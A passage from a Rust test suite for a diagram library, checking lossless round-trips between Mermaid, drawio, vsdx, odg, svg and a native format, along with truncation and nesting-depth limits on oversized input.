            r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><UserObject id="u1" label="Obj" link="{big_link}" notes="{big_prop}"><mxCell vertex="1" parent="1"><mxGeometry x="0" y="0" width="96" height="48" as="geometry"/></mxCell></UserObject></root></mxGraphModel></diagram></mxfile>"#
        );
        let (doc_uo, loaded_uo) = drawio::read(big_uo.as_bytes()).map_err(|e| format!("big UserObject read: {e}"))?;
        let prop_len = doc_uo.pages[0].shapes[0].properties[0].value.len();
        let link_len = doc_uo.pages[0].shapes[0].hyperlinks[0].address.len();
        if prop_len != MAX_FORMULA_BYTES || link_len != MAX_FORMULA_BYTES {
            return Err(format!("expected MAX_FORMULA_BYTES truncation, got prop={prop_len} link={link_len}"));
        }
        if !loaded_uo.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped note for oversized UserObject prop/link".into());
        }
        let nat_uo = write_diagram(&doc_uo, None).map_err(|e| format!("write_diagram uo: {e}"))?;
        let _ = read_diagram(&nat_uo).map_err(|e| format!("read_diagram uo: {e}"))?;

        // #3: Edge already at MAX_TEXT_PER_SHAPE + multiple edgeLabel children stays <= MAX_TEXT_PER_SHAPE and round-trips through native .odiagram!
        let max_edge_txt = "E".repeat(MAX_TEXT_PER_SHAPE);
        let edge_overflow = format!(
            r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="e1" value="{max_edge_txt}" edge="1" parent="1"><mxGeometry relative="1" as="geometry"/></mxCell><mxCell id="el1" value="Child1" style="edgeLabel;" vertex="1" connectable="0" parent="e1"><mxGeometry relative="1" as="geometry"/></mxCell><mxCell id="el2" value="Child2" style="edgeLabel;" vertex="1" connectable="0" parent="e1"><mxGeometry relative="1" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#
        );
        let (doc_eo, loaded_eo) = drawio::read(edge_overflow.as_bytes()).map_err(|e| format!("edge overflow read: {e}"))?;
        let final_len = doc_eo.pages[0].shapes[0].text.plain_string().len();
        if final_len > MAX_TEXT_PER_SHAPE {
            return Err(format!("edge text overflowed MAX_TEXT_PER_SHAPE: {final_len}"));
        }
        if !loaded_eo.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped note for edge+edgeLabel overflow".into());
        }
        let nat_eo = write_diagram(&doc_eo, None).map_err(|e| format!("write_diagram eo: {e}"))?;
        let _ = read_diagram(&nat_eo).map_err(|e| format!("read_diagram eo: {e}"))?;

        // #4: Combined vertex -> edge -> vertex nesting depth > MAX_GROUP_DEPTH (20 + 1 + 20 = 41 > 32) must be refused!
        let mut mixed = String::from(r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/>"#);
        for d in 0..20 {
            let parent = if d == 0 { "1".to_string() } else { format!("a{prev}", prev = d - 1) };
            mixed.push_str(&format!(
                r#"<mxCell id="a{d}" vertex="1" parent="{parent}"><mxGeometry x="1" y="1" width="50" height="50" as="geometry"/></mxCell>"#
            ));
        }
        mixed.push_str(r#"<mxCell id="mid_edge" edge="1" parent="a19"><mxGeometry relative="1" as="geometry"/></mxCell>"#);
        for d in 0..20 {
            let parent = if d == 0 { "mid_edge".to_string() } else { format!("b{prev}", prev = d - 1) };
            mixed.push_str(&format!(
                r#"<mxCell id="b{d}" vertex="1" parent="{parent}"><mxGeometry x="1" y="1" width="50" height="50" as="geometry"/></mxCell>"#
            ));
        }
        mixed.push_str("</root></mxGraphModel></diagram></mxfile>");
        if !matches!(drawio::read(mixed.as_bytes()), Err(drawio::DrawioError::Limit(_))) {
            return Err("combined vertex-over-edge nesting depth 41 (>32) was not refused".into());
        }
        Ok(())
    });

    // 75. Full 10-hop cross-format pipeline:
    //     Mermaid .mmd -> .odiagram -> .vsdx -> .odiagram -> .drawio (compressed)
    //     -> .odiagram -> .odg -> .odiagram -> .svg -> .odiagram
    r.run("cross-format-pipeline-mmd-odiagram-vsdx-drawio-odg-svg", || {
        let mmd = br#"flowchart LR
            subgraph Core["Core Pipeline"]
                A[Ingest API] --> B{Validate}
                B -->|ok| C[(Storage DB)]
                B -->|err| D([Dead Letter])
            end
            C --> E[Analytics]
        "#;
        let expected_labels = ["Ingest API", "Validate", "Storage DB", "Dead Letter", "Analytics"];

        // Hop 1: Mermaid .mmd -> Diagram
        let (d1, m_loaded) = mermaid::read(mmd).map_err(|e| format!("hop1 mmd: {e}"))?;
        assert_diagram_finite(&d1, "hop1-mmd")?;
        if d1.pages.is_empty() || m_loaded.nodes < 5 {
            return Err(format!("hop1 mmd pages={} nodes={}", d1.pages.len(), m_loaded.nodes));
        }
        assert_contains_labels(&d1, &expected_labels, "hop1-mmd")?;

        // Hop 2: -> .odiagram
        let od1 = write_diagram(&d1, None).map_err(|e| format!("hop2 write_diagram: {e}"))?;
        let d2 = read_diagram(&od1).map_err(|e| format!("hop2 read_diagram: {e}"))?;
        assert_diagram_finite(&d2, "hop2-odiagram")?;
        assert_contains_labels(&d2, &expected_labels, "hop2-odiagram")?;

        // Hop 3: -> .vsdx
        let vsdx_bytes = vsdx::write(&d2, Vec::new()).map_err(|e| format!("hop3 vsdx::write: {e}"))?;
        let (d3, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("hop3 vsdx::read: {e}"))?;
        assert_diagram_finite(&d3, "hop3-vsdx")?;
        if d3.pages.len() != d2.pages.len() || d3.pages[0].shapes.len() != d2.pages[0].shapes.len() {
            return Err(format!(
                "hop3 vsdx shape count drift: {} vs {}",
                d3.pages[0].shapes.len(),
                d2.pages[0].shapes.len()
            ));
        }
        assert_contains_labels(&d3, &expected_labels, "hop3-vsdx")?;

        // Hop 4: -> .odiagram
        let od2 = write_diagram(&d3, None).map_err(|e| format!("hop4 write_diagram: {e}"))?;
        let d4 = read_diagram(&od2).map_err(|e| format!("hop4 read_diagram: {e}"))?;
        assert_diagram_finite(&d4, "hop4-odiagram")?;

        // Hop 5: -> .drawio (compressed)
        let drawio_bytes =
            drawio::write_compressed(&d4).map_err(|e| format!("hop5 drawio::write_compressed: {e}"))?;
        let drawio_str = std::str::from_utf8(&drawio_bytes).map_err(|_| "hop5 drawio not UTF-8")?;
        if !drawio_str.contains("compressed=\"true\"") || drawio_str.contains("<mxGraphModel") {
            return Err("hop5 drawio was not compressed".into());
        }
        let (d5, _) = drawio::read(&drawio_bytes).map_err(|e| format!("hop5 drawio::read: {e}"))?;
        assert_diagram_finite(&d5, "hop5-drawio-compressed")?;
        if d5.pages.len() != d4.pages.len() || d5.pages[0].shapes.is_empty() {
            return Err("hop5 drawio lost pages/shapes".into());
        }
        assert_contains_labels(&d5, &expected_labels, "hop5-drawio-compressed")?;

        // Hop 6: -> .odiagram
        let od3 = write_diagram(&d5, None).map_err(|e| format!("hop6 write_diagram: {e}"))?;
        let d6 = read_diagram(&od3).map_err(|e| format!("hop6 read_diagram: {e}"))?;
        assert_diagram_finite(&d6, "hop6-odiagram")?;

        // Hop 7: -> .odg
        let odg_bytes = odg::write(&d6, Vec::new()).map_err(|e| format!("hop7 odg::write: {e}"))?;
        let (d7, _) = odg::read(&odg_bytes).map_err(|e| format!("hop7 odg::read: {e}"))?;
        assert_diagram_finite(&d7, "hop7-odg")?;
        if d7.pages.len() != d6.pages.len() || d7.pages[0].shapes.is_empty() {
            return Err("hop7 odg lost pages/shapes".into());
        }
        assert_contains_labels(&d7, &expected_labels, "hop7-odg")?;

        // Hop 8: -> .odiagram
        let od4 = write_diagram(&d7, None).map_err(|e| format!("hop8 write_diagram: {e}"))?;
        let d8 = read_diagram(&od4).map_err(|e| format!("hop8 read_diagram: {e}"))?;
        assert_diagram_finite(&d8, "hop8-odiagram")?;

        // Hop 9: -> .svg -> svg::read
        let svg_str = write_page_svg(&d8, 0, &StubFonts, &DrawOptions::default());
        let (d9, _) = svg::read(svg_str.as_bytes()).map_err(|e| format!("hop9 svg::read: {e}"))?;
        assert_diagram_finite(&d9, "hop9-svg")?;
        if d9.pages.is_empty() || d9.pages[0].shapes.is_empty() {
            return Err("hop9 svg produced empty page/shapes".into());
        }
        assert_contains_labels(&d9, &expected_labels, "hop9-svg")?;

        // Hop 10: -> final .odiagram + display list verification
        let od5 = write_diagram(&d9, None).map_err(|e| format!("hop10 write_diagram: {e}"))?;
        let d10 = read_diagram(&od5).map_err(|e| format!("hop10 read_diagram: {e}"))?;
        assert_diagram_finite(&d10, "hop10-odiagram")?;
        let items = draw_page(&d10, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("hop10 draw_page produced empty display list".into());
        }
        Ok(())
    });

    // 76. Lossless .vsdx Theme (visio/theme/theme1.xml), [Content_Types], rels, and ThemeSlot colors
    r.run("vsdx-lossless-theme-and-theme-slots-roundtrip", || {
        let mut doc = Diagram::new();
        doc.title = "Theme Symmetry".into();
        doc.theme = Theme {
            name: "Nordic Slate".into(),
            colors: [
                0x111827, 0xF9FAFB, 0x334155, 0xE2E8F0,
                0x0EA5E9, 0xF97316, 0x10B981, 0xEAB308,
                0x8B5CF6, 0xEC4899, 0x0284C7, 0x6D28D9,
            ],
            major_font: "Space Grotesk".into(),
            minor_font: "JetBrains Mono".into(),
        };
        let mut s1 = Shape::new_rect(1, 1.0, 5.0, 2.0, 1.0);
        s1.style.fill = Some(Fill::Solid(Color::ThemeSlot { slot: 4, tint: 0, shade: 0, alpha: 255 }));
        s1.style.stroke = Some(Stroke {
            color: Some(Color::ThemeSlot { slot: 5, tint: 0, shade: 20_000, alpha: 204 }),
            width_pt: 1.5,
            ..Default::default()
        });
        doc.pages[0].add_shape(s1);

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        // Verify raw OPC package parts directly.
        let z = Archive::open(&vsdx_bytes).map_err(|e| format!("open zip: {e}"))?;
        let theme_entry = z.find("visio/theme/theme1.xml").ok_or("missing visio/theme/theme1.xml")?;
        let theme_raw = z.read(theme_entry).map_err(|e| format!("read theme1.xml: {e}"))?;
        let theme_xml = std::str::from_utf8(&theme_raw).map_err(|_| "theme1.xml not UTF-8")?;
        if !theme_xml.contains("Nordic Slate")
            || !theme_xml.contains("0EA5E9")
            || !theme_xml.contains("Space Grotesk")
            || !theme_xml.contains("JetBrains Mono")
        {
            return Err("theme1.xml missing expected clrScheme/fontScheme entries".into());
        }
        let ct_entry = z.find("[Content_Types].xml").ok_or("missing [Content_Types].xml")?;
        let ct_raw = z.read(ct_entry).map_err(|e| e.to_string())?;
        let ct_xml = std::str::from_utf8(&ct_raw).map_err(|_| "CT not UTF-8")?;
        if !ct_xml.contains("/visio/theme/theme1.xml") || !ct_xml.contains(vsdx::CT_THEME) {
            return Err("[Content_Types].xml missing theme1.xml override".into());
        }
        let rels_entry = z
            .find("visio/_rels/document.xml.rels")
            .ok_or("missing document.xml.rels")?;
        let rels_raw = z.read(rels_entry).map_err(|e| e.to_string())?;
        let rels_xml = std::str::from_utf8(&rels_raw).map_err(|_| "rels not UTF-8")?;
        if !rels_xml.contains(vsdx::REL_THEME) || !rels_xml.contains("theme/theme1.xml") {
            return Err("document.xml.rels missing theme relationship".into());
        }

        // Read back and double round-trip through .odiagram -> .vsdx -> read.
        let (rt1, _) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        if rt1.theme != doc.theme {
            return Err(format!("theme mismatch after vsdx round-trip: {:?} vs {:?}", rt1.theme, doc.theme));
        }
        let r_s1 = rt1.pages[0].shape(1).ok_or("missing shape 1")?;
        let expected_fill = Color::ThemeSlot { slot: 4, tint: 0, shade: 0, alpha: 255 }.resolve(&doc.theme, &doc.palette);
        match &r_s1.style.fill {
            Some(Fill::Solid(c)) if c.resolve(&rt1.theme, &rt1.palette) == expected_fill => {}
            other => return Err(format!("ThemeSlot fill did not resolve cleanly: {other:?}")),
        }
        let od = write_diagram(&rt1, None).map_err(|e| e.to_string())?;
        let rt_od = read_diagram(&od).map_err(|e| e.to_string())?;
        let vsdx2 = vsdx::write(&rt_od, Vec::new()).map_err(|e| e.to_string())?;
        let (rt2, _) = vsdx::read(&vsdx2).map_err(|e| e.to_string())?;
        if rt2.theme != doc.theme {
            return Err("theme drifted on double round-trip".into());
        }
        Ok(())
    });

    // 77. Lossless .vsdx live <Section N="Field">/<fld> & Architectural Dimension Lines
    r.run("vsdx-lossless-live-fields-and-dimension-lines", || {
        let mut doc = Diagram::new();
        doc.title = "Floor Plan Spec".into();
        doc.pages[0].name = "Level 1".into();
        doc.pages[0].page_scale = 1.0;
        doc.pages[0].drawing_scale = 100.0;
        doc.pages[0].unit = Unit::M;

        let mut p2 = Page::new(2, "Level 2");
        p2.page_scale = 1.0;
        p2.drawing_scale = 100.0;
        p2.unit = Unit::M;
        doc.pages.push(p2);
        doc.next_id = 10;

        // Live multi-field title block shape (PageName, PageNumber, NumberOfPages, Prop.Rev, trailing-zero numeric cached).
        let mut tb = Shape::new_rect(1, 0.5, 0.5, 4.0, 1.0);
        tb.properties.push(ShapeProperty {
            name: "Rev".into(),
            label: "Revision".into(),
            value: "R3.0".into(),
            ..Default::default()
        });
        tb.text = ShapeText {
            runs: vec![
                TextRun { text: "Sheet: ".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "Level 1".into(), char_ix: 0, para_ix: 0, field_ix: Some(0) },
                TextRun { text: " (".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "1".into(), char_ix: 0, para_ix: 0, field_ix: Some(1) },
                TextRun { text: "/".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "2".into(), char_ix: 0, para_ix: 0, field_ix: Some(2) },
                TextRun { text: ") Rev ".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "R3.0".into(), char_ix: 0, para_ix: 0, field_ix: Some(3) },
                TextRun { text: " Scale ".into(), char_ix: 0, para_ix: 0, field_ix: None },
                TextRun { text: "4.50".into(), char_ix: 0, para_ix: 0, field_ix: Some(4) },
            ],
            char_styles: vec![CharStyle::default()],
            para_styles: vec![ParaStyle::default()],
            tabs: Vec::new(),
            fields: vec![
                TextField { ix: 0, formula: "PAGENAME()".into(), format: "".into(), cached: "Level 1".into() },
                TextField { ix: 1, formula: "PAGENUMBER()".into(), format: "0".into(), cached: "1".into() },
                TextField { ix: 2, formula: "NUMBEROFPAGES()".into(), format: "0".into(), cached: "2".into() },
                TextField { ix: 3, formula: "Prop.Rev".into(), format: "".into(), cached: "R3.0".into() },
                TextField { ix: 4, formula: "".into(), format: "0.00".into(), cached: "4.50".into() },
            ],
            xform: None,
        };
        doc.pages[0].add_shape(tb);

        // Create genuine Horizontal (Meters), Vertical (FeetInches), and Aligned (Millimeters) Dimension Lines.
        let (dh_id, ops_h) = create_dimension_line_ops(
            &doc,
            0,
            (1.0, 2.0),
            (5.0, 2.0),
            0.45,
            DimensionKind::Horizontal,
            DimensionUnit::Meters,
        )?;
        for op in ops_h {
            let _ = op.apply(&mut doc);
        }
        let (dv_id, ops_v) = create_dimension_line_ops(
            &doc,
            0,
            (6.0, 2.0),
            (6.0, 4.5),
            0.35,
            DimensionKind::Vertical,
            DimensionUnit::FeetInches,
        )?;
        for op in ops_v {
            let _ = op.apply(&mut doc);
        }
        let (da_id, ops_a) = create_dimension_line_ops(
            &doc,
            0,
            (1.0, 5.0),
            (4.0, 9.0),
            0.30,
            DimensionKind::Aligned,
            DimensionUnit::Millimeters,
        )?;
        for op in ops_a {
            let _ = op.apply(&mut doc);
        }

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let z = Archive::open(&vsdx_bytes).map_err(|e| e.to_string())?;
        let p1_entry = z.find("visio/pages/page1.xml").ok_or("missing page1.xml")?;
        let p1_raw = z.read(p1_entry).map_err(|e| e.to_string())?;
        let p1_xml = std::str::from_utf8(&p1_raw).map_err(|_| "page1.xml not UTF-8")?;
        if !p1_xml.contains("<Section N=\"Field\">")
            || !p1_xml.contains("<fld IX=\"0\">")
            || !p1_xml.contains("DIMFORMAT(")
            || !p1_xml.contains("N=\"DimUnit\"")
        {
            return Err("page1.xml missing Field / fld / DIMFORMAT / DimUnit elements".into());
        }

        let (mut rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        assert_diagram_finite(&rt, "vsdx-fields-dims")?;

        let r_tb = rt.pages[0].shape(1).ok_or("missing tb")?;
        if r_tb.text.fields.len() != 5 {
            return Err(format!("expected 5 fields, got {}", r_tb.text.fields.len()));
        }
        if r_tb.text.fields[4].cached != "4.50" || r_tb.text.fields[4].format != "0.00" {
            return Err(format!("trailing zero or format lost on field 4: {:?}", r_tb.text.fields[4]));
        }
        if r_tb.text.plain_string() != "Sheet: Level 1 (1/2) Rev R3.0 Scale 4.50" {
            return Err(format!("multi-field plain_string mismatch: {:?}", r_tb.text.plain_string()));
        }

        for (did, expected_unit, expected_kind) in [
            (dh_id, "Meters", "Horizontal"),
            (dv_id, "FeetInches", "Vertical"),
            (da_id, "Millimeters", "Aligned"),
        ] {
            let ds = rt.pages[0].shape(did).ok_or("missing dimension shape")?;
            if !ds.is_1d || ds.geoms.len() != 2 {
                return Err(format!("dimension {did} lost 1D/extension ticks: is_1d={} geoms={}", ds.is_1d, ds.geoms.len()));
            }
            if ds.cells.get("User.DimUnit").and_then(|c| c.val.as_str()) != Some(expected_unit) {
                return Err(format!("dimension {did} lost User.DimUnit={expected_unit}"));
            }
            if ds.cells.get("User.DimKind").and_then(|c| c.val.as_str()) != Some(expected_kind) {
                return Err(format!("dimension {did} lost User.DimKind={expected_kind}"));
            }
            let fld = ds.text.fields.first().ok_or("dimension missing TextField")?;
            if !fld.formula.starts_with("DIMFORMAT(") {
                return Err(format!("dimension {did} lost DIMFORMAT formula: {}", fld.formula));
            }
        }

        // Verify live recalculation STILL works after .vsdx round-trip: stretch horizontal dim from 4 in -> 10 in (at 100x = 1000 in = 25.40 m)!
        if let Some(ds) = rt.pages[0].shape_mut(dh_id) {
            if let Some(l) = ds.line_1d.as_mut() {
                l.end_x = 11.0;
            }
        }
        let resolved = resolve_shape_fields(
            &rt,
            0,
            rt.pages[0].shape(dh_id).ok_or("missing dh_id")?,
        );
        if resolved.plain_string() != "25.40 m" {
            return Err(format!("live DIMFORMAT recalc after vsdx round-trip mismatch: {:?}", resolved.plain_string()));
        }
        Ok(())
    });

    // 78. Lossless .vsdx Connection Points + Static Glue + Hyperlinks + Auto-Synthesized Structure Relationships
    r.run("vsdx-lossless-connections-static-glue-hyperlinks-structure", || {
        let mut doc = Diagram::new();
        let long_url = format!("https://docs.atrium.example/spec/{}", "x".repeat(2400));

        let mut lane = Shape::new_rect(1, 0.5, 4.0, 6.0, 3.0);
        lane.structure = Structure {
            kind: StructureKind::Swimlane { horizontal: false, header_in: 0.45 },
            members: vec![2, 3],
            relationships: None, // must be auto-synthesized on write!
        };

        let mut a = Shape::new_rect(2, 1.0, 4.5, 2.0, 1.2);
        a.connection_points = vec![
            ConnectionPoint { ix: Some(0), name: None, x: 2.0, y: 0.6, dir_x: 1.0, dir_y: 0.0, kind: 1, del: false },
            ConnectionPoint { ix: None, name: Some("PortTop".into()), x: 1.0, y: 1.2, dir_x: 0.0, dir_y: 1.0, kind: 2, del: false },
            ConnectionPoint { ix: Some(2), name: None, x: 0.0, y: 0.6, dir_x: -1.0, dir_y: 0.0, kind: 0, del: true },
        ];
        a.hyperlinks = vec![
            Hyperlink {
                name: "PrimarySpec".into(),
                description: "Full Long URL".into(),
                address: long_url.clone(),
                sub_address: "Section4".into(),
                new_window: true,
            },
            Hyperlink {
                name: "".into(),
                description: "Fallback Row Name".into(),
                address: "https://example.org/alt".into(),
                sub_address: "".into(),
                new_window: false,
            },
        ];

        let mut b = Shape::new_rect(3, 4.2, 4.5, 2.0, 1.2);
        b.connection_points = vec![
            ConnectionPoint { ix: None, name: Some("PortIn".into()), x: 0.0, y: 0.6, dir_x: -1.0, dir_y: 0.0, kind: 0, del: false },
        ];

        let mut callout = Shape::new_rect(4, 1.0, 2.0, 2.0, 0.8);
        callout.structure = Structure {
            kind: StructureKind::Callout { target: Some(2) },
            members: Vec::new(),
            relationships: None,
        };

        let conn = Shape::new_connector(5, 3.0, 5.1, 4.2, 5.1);

        doc.pages[0].add_shape(lane);
        doc.pages[0].add_shape(a);
        doc.pages[0].add_shape(b);
        doc.pages[0].add_shape(callout);
        doc.pages[0].add_shape(conn);
        doc.pages[0].connects.push(Connect {
            from_sheet: 5,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 2,
            to_cell: "Connections.X0".into(),
            to_part: TO_PART_CONNECTION_BASE,
        });
        doc.pages[0].connects.push(Connect {
            from_sheet: 5,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 3,
            to_cell: "Connections.PortIn.X".into(),
            to_part: TO_PART_CONNECTION_BASE,
        });

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        let od = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let rt2 = read_diagram(&od).map_err(|e| e.to_string())?;

        let r_lane = rt2.pages[0].shape(1).ok_or("missing lane")?;
        match r_lane.structure.kind {
            StructureKind::Swimlane { horizontal: false, header_in } if (header_in - 0.45).abs() < 1e-6 => {}
            ref other => return Err(format!("swimlane kind mismatch: {other:?}")),
        }
        if r_lane.structure.members != vec![2, 3] {
            return Err(format!("swimlane members lost: {:?}", r_lane.structure.members));
        }
        let r_a = rt2.pages[0].shape(2).ok_or("missing shape a")?;
        if r_a.connection_points.len() != 3
            || r_a.connection_points[0].ix != Some(0)
            || r_a.connection_points[1].name.as_deref() != Some("PortTop")
            || !r_a.connection_points[2].del
        {
            return Err(format!("connection points mismatch: {:?}", r_a.connection_points));
        }
        if r_a.hyperlinks.len() != 2
            || r_a.hyperlinks[0].address != long_url
            || r_a.hyperlinks[0].sub_address != "Section4"
            || !r_a.hyperlinks[0].new_window
            || r_a.hyperlinks[1].name != "Row_2"
        {
            return Err(format!("hyperlinks mismatch: {:?}", r_a.hyperlinks));
        }
        let r_co = rt2.pages[0].shape(4).ok_or("missing callout")?;
        if r_co.structure.kind != (StructureKind::Callout { target: Some(2) }) {
            return Err(format!("callout target lost: {:?}", r_co.structure.kind));
        }
        if rt2.pages[0].connects.len() != 2
            || !rt2.pages[0].connects[0].is_static()
            || rt2.pages[0].connects[1].to_cell != "Connections.PortIn.X"
        {
            return Err(format!("static glue connects lost: {:?}", rt2.pages[0].connects));
        }
        Ok(())
    });

    // 79. Lossless .vsdx DataGraphics (all 4 rule types + UTF-8/delimiter escaping + master_id)
    r.run("vsdx-lossless-data-graphics-all-4-rule-types", || {
        let mut doc = Diagram::new();
        let mut s = Shape::new_rect(1, 1.0, 4.0, 2.5, 1.4);
        s.text = ShapeText::plain("Cluster Node");
        s.properties.push(ShapeProperty { name: "Status".into(), value: "OK;Primary|A=1".into(), ..Default::default() });
        s.properties.push(ShapeProperty { name: "CPU".into(), value: "72.5".into(), prop_type: PropType::Number, ..Default::default() });
        s.properties.push(ShapeProperty { name: "Latency".into(), value: "42".into(), prop_type: PropType::Number, ..Default::default() });

        let dg = DataGraphic {
            master_id: Some(20),
            rules: vec![
                DataGraphicRule::ColorByValue {
                    prop: "Status".into(),
                    rules: vec![
                        ("OK;Primary|A=1".into(), Color::Rgba(rgba(0x16, 0xA3, 0x4A, 0xFF))),
                        ("Warn:Café%50".into(), Color::ThemeSlot { slot: 5, tint: 25_000, shade: 0, alpha: 240 }),
                        ("Off,Down".into(), Color::PaletteIndex(2)),
                    ],
                },
                DataGraphicRule::TextCallout {
                    prop: "Status".into(),
                    label: "State (100% | live)".into(),
                },
                DataGraphicRule::DataBar {
                    prop: "CPU".into(),
                    min: 0.0,
                    max: 100.0,
                    color: Color::Rgba(rgba(0x25, 0x63, 0xEB, 0xEE)),
                },
                DataGraphicRule::IconSet {
                    prop: "Latency".into(),
                    thresholds: vec![10.0, 50.0, 120.5],
                },
            ],
        };
        s.data_graphic = Some(dg.clone());
        doc.pages[0].add_shape(s);

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let z = Archive::open(&vsdx_bytes).map_err(|e| e.to_string())?;
        let p1_entry = z.find("visio/pages/page1.xml").ok_or("missing page1.xml")?;
        let p1_raw = z.read(p1_entry).map_err(|e| e.to_string())?;
        let p1_xml = std::str::from_utf8(&p1_raw).map_err(|_| "page1.xml not UTF-8")?;
        if !p1_xml.contains("N=\"AtriumDataGraphic\"") || !p1_xml.contains("N=\"DataGraphic\" V=\"20\"") {
            return Err("page1.xml missing User.AtriumDataGraphic or DataGraphic cell".into());
        }

        let (rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        let r_s = rt.pages[0].shape(1).ok_or("missing shape 1")?;
        if r_s.data_graphic.as_ref() != Some(&dg) {
            return Err(format!("DataGraphic round-trip mismatch:\n got: {:?}\nwant: {:?}", r_s.data_graphic, Some(&dg)));
        }
        // Native round-trip + draw_page lowering.
        let od = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let rt_od = read_diagram(&od).map_err(|e| e.to_string())?;
        if rt_od.pages[0].shape(1).and_then(|x| x.data_graphic.as_ref()) != Some(&dg) {
            return Err("DataGraphic drifted through .odiagram".into());
        }
        let items = draw_page(&rt_od, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page on DataGraphic shape produced empty display list".into());
        }
        Ok(())
    });

    // 80. Compressed .drawio round-trip: multi-page + nested swimlanes + <UserObject> hyperlinks +
    //     Shape Data + curved/orthogonal connectors + live Dimension Line readouts
    r.run("drawio-compressed-multipage-swimlanes-hyperlinks-dimensions", || {
        let mut doc = Diagram::new();
        doc.pages.clear();

        // Page 1: Nested vertical swimlane + horizontal container + hyperlinked vertices/edges + live Dimension Line.
        let mut p1 = Page::new(1, "Architecture & Plan");
        p1.width_in = 12.0;
        p1.height_in = 8.0;
        p1.page_scale = 1.0;
        p1.drawing_scale = 100.0;
        p1.unit = Unit::M;

        let mut pool = Shape::new_rect(10, 0.5, 2.0, 6.5, 5.0);
        pool.text = ShapeText::plain("Backend Pool");
        pool.structure = Structure {
            kind: StructureKind::Swimlane { horizontal: false, header_in: 0.4 },
            members: vec![11],
            relationships: None,
        };

        let mut sub_lane = Shape::new_rect(11, 1.2, 2.5, 5.4, 4.0);
        sub_lane.text = ShapeText::plain("API Tier");
        sub_lane.structure = Structure {
            kind: StructureKind::Container { margin_in: 0.2, lock_membership: false },
            members: vec![12, 13],
            relationships: None,
        };

        let mut svc_a = Shape::new_rect(12, 1.6, 4.5, 1.8, 1.0);
        svc_a.text = ShapeText::plain("Auth Service");
        svc_a.properties.push(ShapeProperty { name: "Owner".into(), value: "Security".into(), ..Default::default() });
        svc_a.hyperlinks.push(Hyperlink {
            name: "Runbook".into(),
            address: "https://wiki.atrium.example/auth".into(),
            new_window: true,
            ..Default::default()
        });

        let mut svc_b = Shape::new_rect(13, 4.4, 4.5, 1.8, 1.0);
        svc_b.text = ShapeText::plain("Token Store");
        svc_b.geoms = vec![GeomSection {
            ix: 0,
            rows: vec![GeomRow::Preset { name: "can".into(), adj: Vec::new() }],
            ..Default::default()
        }];

        // Orthogonal connector with hyperlink + Shape Data + label.
        let mut edge1 = Shape::new_connector(14, 3.4, 5.0, 4.4, 5.0);
        if let Some(l) = edge1.line_1d.as_mut() {
            l.route_style = 1;
            l.route_ext = 1;
        }
        edge1.text = ShapeText::plain("gRPC");
        edge1.hyperlinks.push(Hyperlink {
            name: "Proto".into(),
            address: "https://wiki.atrium.example/grpc".into(),
            ..Default::default()
        });
        edge1.properties.push(ShapeProperty { name: "Protocol".into(), value: "TLS1.3".into(), ..Default::default() });

        p1.add_shape(pool);
        p1.add_shape(sub_lane);
        p1.add_shape(svc_a);
        p1.add_shape(svc_b);
        p1.add_shape(edge1);
        p1.connects.push(Connect {
            from_sheet: 14,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 12,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p1.connects.push(Connect {
            from_sheet: 14,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 13,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });

        // Page 2: Curved connector.
        let mut p2 = Page::new(2, "Curved Flows");
        p2.width_in = 10.0;
        p2.height_in = 7.0;
        let mut n1 = Shape::new_rect(20, 1.0, 3.0, 2.0, 1.0);
        n1.text = ShapeText::plain("Producer");
        let mut n2 = Shape::new_rect(21, 6.0, 3.0, 2.0, 1.0);
        n2.text = ShapeText::plain("Consumer");
        let mut c2 = Shape::new_connector(22, 3.0, 3.5, 6.0, 3.5);
        if let Some(l) = c2.line_1d.as_mut() {
            l.route_style = 1;
            l.route_ext = 2; // curved
        }
        c2.text = ShapeText::plain("events");
        p2.add_shape(n1);
        p2.add_shape(n2);
        p2.add_shape(c2);
        p2.connects.push(Connect {
            from_sheet: 22,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 20,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p2.connects.push(Connect {
            from_sheet: 22,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 21,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });

        doc.pages.push(p1);
        doc.pages.push(p2);
        doc.next_id = 30;

        // Add live Dimension Line on page 1, then move EndX so cached text is stale and MUST resolve live on write!
